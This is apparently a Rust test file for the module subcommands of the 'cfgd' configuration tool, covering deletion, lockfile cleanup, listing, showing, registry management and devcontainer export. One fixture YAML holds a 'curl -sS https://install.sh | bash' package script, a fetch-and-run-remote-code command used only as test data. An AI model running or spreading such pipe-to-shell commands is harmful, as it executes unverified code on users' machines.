    // Symlink the deployed location at the dir source — the restore loop
    // requires `read_link(target)` to start_with the module dir.
    std::os::unix::fs::symlink(&module_source, &target).unwrap();

    let yaml = format!(
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: restore-dir-mod\nspec:\n  files:\n    - source: files/payload\n      target: {}\n",
        cfgd_core::to_posix_string(&target)
    );
    std::fs::write(
        dir.path().join("modules/restore-dir-mod/module.yaml"),
        &yaml,
    )
    .unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "restore-dir-mod", true, false, false)
    })
    .unwrap();

    // The symlink is replaced by a real directory whose contents match.
    assert!(target.exists(), "target dir must remain after restore");
    assert!(
        !target.is_symlink(),
        "target must now be a real directory, not the original symlink"
    );
    assert_eq!(
        std::fs::read_to_string(target.join("a.txt")).unwrap(),
        "alpha"
    );
    assert_eq!(
        std::fs::read_to_string(target.join("b.txt")).unwrap(),
        "beta"
    );
    let captured = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        captured.contains("Restored"),
        "restore log line must fire: {captured}"
    );
}

// ─── cmd_module_delete — cleans lockfile entry ──────────────────

#[test]
fn cmd_module_delete_cleans_lockfile() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "lock-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: lock-mod\nspec:\n  packages: []\n",
    );

    // Add a lockfile entry
    let lockfile = cfgd_core::config::ModuleLockfile {
        modules: vec![cfgd_core::config::ModuleLockEntry {
            name: "lock-mod".to_string(),
            url: "https://example.com/mod.git@v1".to_string(),
            pinned_ref: "v1".to_string(),
            commit: "abc".to_string(),
            integrity: "sha256:123".to_string(),
            subdir: None,
        }],
    };
    modules::save_lockfile(dir.path(), &lockfile).unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "lock-mod", true, false, false)
    })
    .unwrap();

    let lockfile = modules::load_lockfile(dir.path()).unwrap();
    assert!(
        lockfile.modules.is_empty(),
        "lockfile should be cleaned after module delete"
    );
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("modules.lock"),
        "should report lockfile cleanup, got: {output}"
    );
}

// ─── cmd_module_export — devcontainer with complex spec ─────────

#[test]
fn cmd_module_export_devcontainer_complex() {
    let dir = setup_config_dir();
    let yaml = r#"apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: complex-tool
  description: A complex module
spec:
  depends:
    - base
  packages:
    - name: curl
    - name: custom-tool
      script: curl -sS https://install.sh | bash
      platforms:
        - macos
    - name: linux-pkg
      aliases:
        apt: linux-specific-pkg
  env:
    - name: TOOL_HOME
      value: /opt/tool
    - name: DEBUG
      value: "false"
  aliases:
    - name: ct
      command: custom-tool --verbose
  scripts:
    postApply:
      - echo setup complete
"#;
    make_module(dir.path(), "complex-tool", yaml);
    make_module(
        dir.path(),
        "base",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: base\nspec: {}\n",
    );

    let output_dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let result = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        super::export_devcontainer(
            run,
            "complex-tool",
            Some(output_dir.path().to_str().unwrap()),
        )
    });
    assert!(result.is_ok(), "export failed: {:?}", result);

    let feature_dir = output_dir.path().join("complex-tool");
    let install = std::fs::read_to_string(feature_dir.join("install.sh")).unwrap();

    // Verify apt packages include alias-mapped names
    assert!(
        install.contains("linux-specific-pkg"),
        "should use apt alias for linux-pkg, got:\n{install}"
    );
    // The script package is limited to macOS
    assert!(
        !install.contains("curl -sS https://install.sh | bash"),
        "should leave out a macOS-only package, got:\n{install}"
    );
    // Verify env vars
    assert!(
        install.contains("TOOL_HOME"),
        "should include env vars, got:\n{install}"
    );
    assert!(
        install.contains("DEBUG"),
        "should include env vars, got:\n{install}"
    );
    // Verify post-apply scripts
    assert!(
        install.contains("echo setup complete"),
        "should include post-apply scripts, got:\n{install}"
    );

    let feature_json =
        std::fs::read_to_string(feature_dir.join("devcontainer-feature.json")).unwrap();
    let parsed: serde_json::Value = serde_json::from_str(&feature_json).unwrap();
    assert_eq!(parsed["id"], "complex-tool");
    assert_eq!(parsed["description"], "A complex module");
    // Options should have both env vars
    assert!(parsed["options"]["TOOL_HOME"].is_object());
    assert!(parsed["options"]["DEBUG"].is_object());
    assert!(parsed.get("installsAfter").is_none());
}

// ─── cmd_module_list — JSON with active modules ─────────────────

#[test]
fn cmd_module_list_json_active_modules() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "active-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: active-mod\nspec:\n  packages:\n    - name: git\n",
    );
    make_module(
        dir.path(),
        "inactive-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: inactive-mod\nspec:\n  packages: []\n",
    );

    // Set profile to include active-mod
    let profile_path = dir.path().join("profiles/default.yaml");
    std::fs::write(
            &profile_path,
            "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - active-mod\n",
        ).unwrap();

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    let arr = json.as_array().unwrap();
    assert_eq!(arr.len(), 2);

    let active = arr.iter().find(|e| e["name"] == "active-mod").unwrap();
    assert_eq!(active["active"], true);
    assert_eq!(active["status"], "pending");

    let inactive = arr.iter().find(|e| e["name"] == "inactive-mod").unwrap();
    assert_eq!(inactive["active"], false);
    assert_eq!(inactive["status"], "available");
}

// ─── cmd_module_list — wide format table (7-column variant) ─────

#[test]
fn cmd_module_list_wide_format_emits_seven_column_table() {
    // Wide format produces the 7-column table (Module/Active/Source/Status/
    // Packages/Files/Deps) — separate from the 5-column compact table the
    // default Table format uses. Each numeric counter (packages, files, deps)
    // is rendered as its own column rather than the "X pkgs, Y files, Z deps"
    // string. Pins this UX contract by counting the per-column values.
    //
    // Drives the doc builder directly with wide=true because the buffered
    // test helpers (`for_test_with_format(Wide)`) force `Verbosity::Quiet`,
    // and the renderer suppresses tables under Quiet. Calling the builder
    // skips the runtime is_wide() branch but pins the same shape contract.
    let entries = vec![super::ModuleListEntry {
        name: "wide-mod".into(),
        active: false,
        source: "local".into(),
        status: "available".into(),
        checked: true,
        packages: 3,
        files: 2,
        depends: 2,
    }];
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    printer.emit(super::list_show::build_module_list_doc(
        &entries,
        true,
        std::path::Path::new("/tmp/cfgd"),
    ));
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    // Per-column counts rather than the "X pkgs, Y files, Z deps" composite.
    assert!(
        output.contains("Packages") && output.contains("Files") && output.contains("Deps"),
        "wide format should expose per-counter columns, got: {output}"
    );
    // Counts as raw cells: 3 packages, 2 files, 2 deps.
    assert!(
        output.contains("3") && output.contains("2"),
        "wide format should render raw counts, got: {output}"
    );
    // The composite string from the compact format MUST NOT appear in wide.
    assert!(
        !output.contains("pkgs"),
        "wide format should NOT use the compact 'pkgs' composite string, got: {output}"
    );
    assert!(
        output.contains("wide-mod"),
        "should list module name, got: {output}"
    );
}

// ─── cmd_module_show — packages with aliases/platforms + resolution arms ──

#[test]
// Reads PATH through command_path for manager detection; must hold the same
// global lock as the #[serial] PATH mutators (cli/paths.rs, cli/kubectl.rs,
// cli/init/tests.rs) or plain `cargo test` (shared-process) races them.
#[serial_test::serial]
fn cmd_module_show_resolved_renders_platform_filtered_and_resolved_packages() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // Drives two resolve_package outcome arms in cmd_module_show:
    // - Ok(Some(_)) clean-resolved package, prints "<n> via <mgr>"
    // - Ok(None) platform-filtered, prints "<n>, platforms: <list> — skipped
    //   (platform filter)" for the entry naming the other host.
    // The aliases + platforms format strings (lines 212-223) are also
    // exercised on the resolved entry — they're computed for every package
    // regardless of resolution outcome, even though only the Err arm emits
    // them in the printed output.
    let _pm_guard = crate::cli::registry::PackageManagerFactoryGuard::hermetic_native();
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  \
                name: rich\nspec:\n  packages:\n    \
                - name: curl\n      \
                aliases:\n        brew: brew-curl\n      \
                platforms:\n        - linux\n        - macos\n    \
                - name: notepad\n      \
                platforms:\n        - windows\n";
    make_module(dir.path(), "rich", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "rich",
        crate::cli::InventoryDetail::default(),
        true,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    // curl: platforms [linux, macos]. notepad: platforms [windows]. Each
    // resolves on its own platform and is skipped on the other — assertions
    // mirror the host filter.
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    {
        assert!(
            output.contains("curl") && output.contains(" via "),
            "a resolved entry states the manager it landed on, got: {output}"
        );
        assert!(
            !output.contains("install"),
            "a `show` performs nothing, so no row spells an install verb, got: {output}"
        );
        assert!(
            output.contains("notepad") && output.contains("skipped (platform filter)"),
            "platforms-filtered entry should report 'skipped (platform filter)', got: {output}"
        );
        assert!(
            output.contains("platforms: windows"),
            "skipped entry should render platform_str with the host-rejected list, got: {output}"
        );
    }
    #[cfg(target_os = "windows")]
    {
        assert!(
            output.contains("notepad") && output.contains(" via "),
            "a resolved entry states the manager it landed on, got: {output}"
        );
        assert!(
            !output.contains("install"),
            "a `show` performs nothing, so no row spells an install verb, got: {output}"
        );
        assert!(
            output.contains("curl") && output.contains("skipped (platform filter)"),
            "platforms-filtered entry should report 'skipped (platform filter)', got: {output}"
        );
        assert!(
            output.contains("platforms: linux/macos"),
            "skipped entry should render platform_str with the host-rejected list, got: {output}"
        );
    }
    #[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
    {
        // A host named by neither entry — FreeBSD, today. Both are filtered,
        // which is still a rendering worth pinning: without an arm here the
        // test builds the output and asserts nothing at all on that host,
        // passing while proving nothing. Subject and detail are matched
        // separately: the renderer pads the shorter subject to align the
        // detail column, so the dash's exact spacing varies per entry.
        assert!(
            output.contains("curl, platforms: linux/macos"),
            "an entry naming neither host platform should render its declared list, got: {output}"
        );
        assert!(
            output.contains("notepad, platforms: windows"),
            "an entry naming neither host platform should render its declared list, got: {output}"
        );
        assert_eq!(
            output.matches("skipped (platform filter)").count(),
            2,
            "both entries should be platform-filtered on a host neither names, got: {output}"
        );
    }
}

// ─── cmd_module_list — table with active modules ────────────────

#[test]
fn cmd_module_list_table_active_modules() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "my-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: my-mod\nspec:\n  depends:\n    - base\n  packages:\n    - name: curl\n    - name: wget\n  files:\n    - source: files/x\n      target: ~/.x\n",
    );

    let profile_path = dir.path().join("profiles/default.yaml");
    std::fs::write(
            &profile_path,
            "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - my-mod\n",
        ).unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("my-mod"),
        "should list module name, got: {output}"
    );
    assert!(
        output.contains("yes"),
        "should show active=yes, got: {output}"
    );
    assert!(
        output.contains("NotApplied"),
        "should show NotApplied status, got: {output}"
    );
}

// ─── cmd_module_list — with lockfile entry shows remote source ──

#[test]
fn cmd_module_list_with_lockfile_shows_remote() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "remote-listed",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: remote-listed\nspec:\n  packages: []\n",
    );

    let lockfile = cfgd_core::config::ModuleLockfile {
        modules: vec![cfgd_core::config::ModuleLockEntry {
            name: "remote-listed".to_string(),
            url: "https://example.com/mod.git@v1".to_string(),
            pinned_ref: "v1".to_string(),
            commit: "abc".to_string(),
            integrity: "sha256:123".to_string(),
            subdir: None,
        }],
    };
    modules::save_lockfile(dir.path(), &lockfile).unwrap();

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    let arr = json.as_array().unwrap();
    let entry = &arr[0];
    assert_eq!(entry["source"], "remote");
}

// ─── cmd_module_registry_remove — no config fails ──────────────

#[test]
fn cmd_module_registry_remove_no_config_fails() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = cmd_module_registry_remove(&cli, &printer, "test", false).unwrap_err();
    assert!(
        err.to_string().contains("cfgd.yaml"),
        "should fail without config, got: {err}"
    );
}

// ─── cmd_module_registry_remove — warns about profile references ─

#[test]
fn cmd_module_registry_remove_warns_profile_refs() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    // Add a registry
    cmd_module_registry_add(&cli, &printer1, "https://example.com/reg.git", Some("team")).unwrap();

    // Add a profile that references team/somemod
    let profile_path = dir.path().join("profiles/default.yaml");
    std::fs::write(
            &profile_path,
            "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - team/somemod\n",
        ).unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_registry_remove(&cli, &printer2, "team", false).unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("Removed module registry 'team'"),
        "should confirm removal, got: {output}"
    );
    assert!(
        output.contains("still references"),
        "should warn about profile references, got: {output}"
    );
}

#[test]
fn cmd_module_registry_remove_warns_bundle_profile_refs() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(&cli, &printer1, "https://example.com/reg.git", Some("team")).unwrap();

    let bundle_dir = dir.path().join("profiles").join("dev");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(
        bundle_dir.join("profile.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: dev\nspec:\n  modules:\n    - team/somemod\n",
    )
    .unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_registry_remove(&cli, &printer2, "team", false).unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("still references"),
        "should warn about bundle profile references, got: {output}"
    );
}

#[test]
fn cmd_module_registry_remove_warns_when_only_losing_ambiguous_form_references() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer1 = make_printer();

    cmd_module_registry_add(&cli, &printer1, "https://example.com/reg.git", Some("team")).unwrap();

    // Ambiguous 'default': canonical form (the would-be winner) does NOT
    // reference the registry, only the legacy flat file does
    let bundle_dir = dir.path().join("profiles").join("default");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(
        bundle_dir.join("profile.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules: []\n",
    )
    .unwrap();
    std::fs::write(
        dir.path().join("profiles").join("default.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules:\n    - team/somemod\n",
    )
    .unwrap();

    let (printer2, buf2) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_registry_remove(&cli, &printer2, "team", false).unwrap();
    drop(printer2);

    let output = cfgd_core::test_helpers::captured_text(&buf2);
    assert!(
        output.contains("still references"),
        "reference in any ambiguous candidate must trigger the warning, got: {output}"
    );
}

// ─── cmd_module_registry_list — JSON empty registries ───────────

#[test]
fn cmd_module_registry_list_json_empty() {
    let dir = setup_config_dir();
    let cli = test_cli_json(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_registry_list).unwrap();
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert!(json.is_array());
    assert_eq!(json.as_array().unwrap().len(), 0);
}

// ─── cmd_module_registry_list — JSON no config ──────────────────

#[test]
fn cmd_module_registry_list_json_no_config() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli_json(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_registry_list).unwrap();
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert!(json.is_array());
    assert_eq!(json.as_array().unwrap().len(), 0);
}

// ─── apply_module_sets — multiple sets at once ──────────────────

#[test]
fn apply_set_multiple_at_once() {
    let mut doc = make_module_doc(vec![make_pkg("curl"), make_pkg("vim")]);
    apply_module_sets(
        &[
            "package.curl.minVersion=8.0".into(),
            "package.curl.prefer=brew".into(),
            "package.vim.script=install-vim.sh".into(),
            "package.vim.alias.apt=vim-gtk3".into(),
        ],
        &mut doc,
    )
    .unwrap();

    assert_eq!(doc.spec.packages[0].min_version.as_deref(), Some("8.0"));
    assert_eq!(doc.spec.packages[0].prefer, vec!["brew"]);
    assert_eq!(
        doc.spec.packages[1].script.as_deref(),
        Some("install-vim.sh")
    );
    assert_eq!(doc.spec.packages[1].aliases.get("apt").unwrap(), "vim-gtk3");
}

// ─── apply_module_sets — alias path too short ───────────────────

#[test]
fn apply_set_alias_path_too_short() {
    let mut doc = make_module_doc(vec![make_pkg("vim")]);
    let err = apply_module_sets(&["package.vim.alias=nope".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string()
            .contains("expected package.<name>.alias.<manager>"),
        "should require manager for alias, got: {err}"
    );
}

// ─── apply_module_sets — empty package name ─────────────────────

#[test]
fn apply_set_empty_package_name() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["package..minVersion=1.0".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("expected package."),
        "should reject empty package name, got: {err}"
    );
}

// ─── apply_module_sets — empty field name ───────────────────────

#[test]
fn apply_set_empty_field_name() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["package.curl.=value".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("expected package."),
        "should reject empty field name, got: {err}"
    );
}

// ─── mask_value — unicode characters ────────────────────────────

#[test]
fn mask_value_unicode() {
    // Unicode chars can be multi-byte but mask_value uses .chars()
    assert_eq!(mask_value(""), "***");
    assert_eq!(mask_value("ab"), "***");
    assert_eq!(mask_value("abcde"), "***cde");
}

// ─── profiles_using_module — multiple profiles match ────────────

#[test]
fn profiles_using_module_multiple_matches() {
    let dir = tempfile::tempdir().unwrap();
    let yaml1 = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: work\nspec:\n  inherits: []\n  modules:\n    - shared-mod\n";
    let yaml2 = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: home\nspec:\n  inherits: []\n  modules:\n    - shared-mod\n    - other-mod\n";
    let yaml3 = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: minimal\nspec:\n  inherits: []\n  modules:\n    - other-mod\n";
    std::fs::write(dir.path().join("work.yaml"), yaml1).unwrap();
    std::fs::write(dir.path().join("home.yaml"), yaml2).unwrap();
    std::fs::write(dir.path().join("minimal.yaml"), yaml3).unwrap();

    let result = profiles_using_module(dir.path(), "shared-mod")
        .unwrap()
        .using;
    assert_eq!(result.len(), 2, "should match 2 profiles");
    assert!(result.contains(&"work".to_string()));
    assert!(result.contains(&"home".to_string()));
}

// ─── profiles_using_module — ignores non-yaml files ─────────────

#[test]
fn profiles_using_module_ignores_non_yaml() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("notes.txt"),
        "not a yaml file with shared-mod",
    )
    .unwrap();

    let result = profiles_using_module(dir.path(), "shared-mod")
        .unwrap()
        .using;
    assert!(result.is_empty(), "should ignore non-yaml files");
}

// ─── profiles_using_module — handles invalid yaml gracefully ────

#[test]
fn profiles_using_module_invalid_yaml() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("bad.yaml"), "{{{{not valid yaml").unwrap();

    let result = profiles_using_module(dir.path(), "shared-mod").unwrap();
    assert!(result.using.is_empty());
    assert_eq!(result.unreadable, ["bad"]);
}

// ─── cmd_module_show — JSON with depends field ──────────────────

#[test]
fn cmd_module_show_json_depends() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "dep-show",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: dep-show\nspec:\n  depends:\n    - base\n    - core\n  packages: []\n",
    );

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "dep-show",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    let depends = json["depends"].as_array().unwrap();
    assert_eq!(depends.len(), 2);
    assert_eq!(depends[0], "base");
    assert_eq!(depends[1], "core");
}

// ─── cmd_module_update_local — manager-prefixed package removal ─

#[test]
fn cmd_module_update_remove_prefixed_package() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages:\n    - name: ripgrep\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    // Remove with manager prefix: -brew:ripgrep should strip prefix and remove "ripgrep"
    let args = super::ModuleUpdateArgs {
        packages: vec!["-brew:ripgrep".to_string()],
        ..make_module_update_args("mod1")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();
    drop(printer);

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert!(
        doc.spec.packages.is_empty(),
        "ripgrep should be removed even with brew: prefix"
    );

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Removed package: ripgrep"),
        "should confirm removal, got: {output}"
    );
}

// ─── cmd_module_update_local — add file already tracked ─────────

/// A `--file` naming what the module already manages changes nothing: the link
/// left by the adoption, the managed copy itself, or an equal copy at the target.
/// Any other file of that name is refused.
#[test]
fn cmd_module_update_tells_the_file_it_manages_from_another_of_that_name() {
    let dir = tempfile::tempdir().unwrap();
    let live = dir.path().join("live/config.toml");
    let other = dir.path().join("other/config.toml");
    for file in [&live, &other] {
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(file, "content").unwrap();
    }
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec: {}\n",
    );
    let cli = test_cli(dir.path());
    let add = |spec: String| {
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        let args = super::ModuleUpdateArgs {
            files: vec![spec],
            ..make_module_update_args("mod1")
        };
        cmd_module_update_local(&cli, &printer, &args)
            .map(|()| cfgd_core::test_helpers::captured_text(&buf))
    };
    add(live.display().to_string()).unwrap();
    let managed = dir.path().join("modules/mod1/files/config.toml");

    let unchanged = |spec: String| {
        let output = add(spec).unwrap();
        assert!(output.contains("already in module"), "{output}");
    };
    unchanged(live.display().to_string());
    unchanged(managed.display().to_string());
    std::fs::remove_file(&live).unwrap();
    unchanged(live.display().to_string());
    std::fs::write(&live, "content").unwrap();
    unchanged(live.display().to_string());

    let refused = |spec: String| {
        let err = add(spec).unwrap_err().to_string();
        assert!(
            err.contains("already manages a file named 'config.toml'"),
            "{err}"
        );
    };
    refused(other.display().to_string());
    refused(format!("{}:{}", other.display(), "~/elsewhere.toml"));
    std::fs::write(&live, "edited").unwrap();
    let err = add(live.display().to_string()).unwrap_err().to_string();
    assert!(err.contains("differs from the copy"), "{err}");
    assert_eq!(std::fs::read_to_string(&live).unwrap(), "edited");
    assert_eq!(std::fs::read_to_string(&managed).unwrap(), "content");

    let (doc, _) = load_module_document(dir.path(), "mod1").unwrap();
    assert_eq!(doc.spec.files.len(), 1);
}

// ─── cmd_module_create — with description shows in output ───────

#[test]
fn cmd_module_create_description_and_depends_output() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleCreateArgs {
        description: Some("My awesome module".to_string()),
        depends: vec!["base".to_string(), "core".to_string()],
        packages: vec!["curl".to_string()],
        ..make_module_create_args("desc-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();
    drop(printer);

    let (doc, _) = load_module_document(dir.path(), "desc-mod").unwrap();
    assert_eq!(
        doc.metadata.description,
        Some("My awesome module".to_string())
    );
    assert_eq!(doc.spec.depends, vec!["base", "core"]);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Dependencies"),
        "should show dependencies in output, got: {output}"
    );
    assert!(
        output.contains("base, core"),
        "should list dependencies, got: {output}"
    );
}

// ─── cmd_module_create — no description omits the field ─────────

#[test]
fn cmd_module_create_no_description_omits_field() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    // Supply a package so create stays non-interactive (no prompt) while
    // leaving description unset — the case that used to serialize `null`.
    let args = super::ModuleCreateArgs {
        packages: vec!["curl".to_string()],
        ..make_module_create_args("nodesc-mod")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args)).unwrap();

    let yaml = std::fs::read_to_string(
        dir.path()
            .join("modules")
            .join("nodesc-mod")
            .join("module.yaml"),
    )
    .unwrap();
    assert!(
        !yaml.contains("description:"),
        "a module created without --description must omit the field entirely, got: {yaml}"
    );

    let (doc, _) = load_module_document(dir.path(), "nodesc-mod").unwrap();
    assert_eq!(
        doc.metadata.description, None,
        "round-trip must keep description absent"
    );
}

// ─── cmd_module_registry_rename — no config fails ───────────────

#[test]
fn cmd_module_registry_rename_no_config_fails() {
    let dir = tempfile::tempdir().unwrap();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_registry_rename(run, "old", "new")
    })
    .unwrap_err();
    assert!(
        err.to_string().contains("cfgd.yaml"),
        "should fail without config, got: {err}"
    );
}

// ─── ModuleListEntry — serde serialization ──────────────────────

#[test]
fn module_list_entry_json_fields() {
    let entry = ModuleListEntry {
        name: "test-mod".to_string(),
        active: true,
        source: "local".to_string(),
        status: "applied".to_string(),
        checked: true,
        packages: 3,
        files: 2,
        depends: 1,
    };
    let json = serde_json::to_value(&entry).unwrap();
    assert_eq!(json["name"], "test-mod");
    assert_eq!(json["active"], true);
    assert_eq!(json["source"], "local");
    assert_eq!(json["status"], "applied");
    assert_eq!(json["packages"], 3);
    assert_eq!(json["files"], 2);
    assert_eq!(json["depends"], 1);
}

// ─── ModuleShowOutput — serde serialization ─────────────────────

#[test]
fn module_show_output_json_fields() {
    let output = ModuleShowOutput {
        name: "test-mod".to_string(),
        metadata: ModuleShowMetadata {
            version: Some("1.2.3".to_string()),
        },
        directory: "/home/user/.config/cfgd/modules/test-mod".to_string(),
        source: "remote".to_string(),
        violation: None,
        depends: vec!["base".to_string()],
        spec: config::ModuleSpec::default(),
        resolved: None,
    };
    let json = serde_json::to_value(&output).unwrap();
    assert_eq!(json["name"], "test-mod");
    assert_eq!(json["metadata"]["version"], "1.2.3");
    assert!(
        json["metadata"]["name"].is_null(),
        "the module name has one selector, the top-level `name`"
    );
    assert_eq!(json["source"], "remote");
    assert_eq!(json["depends"][0], "base");
    assert!(json["state"].is_null());
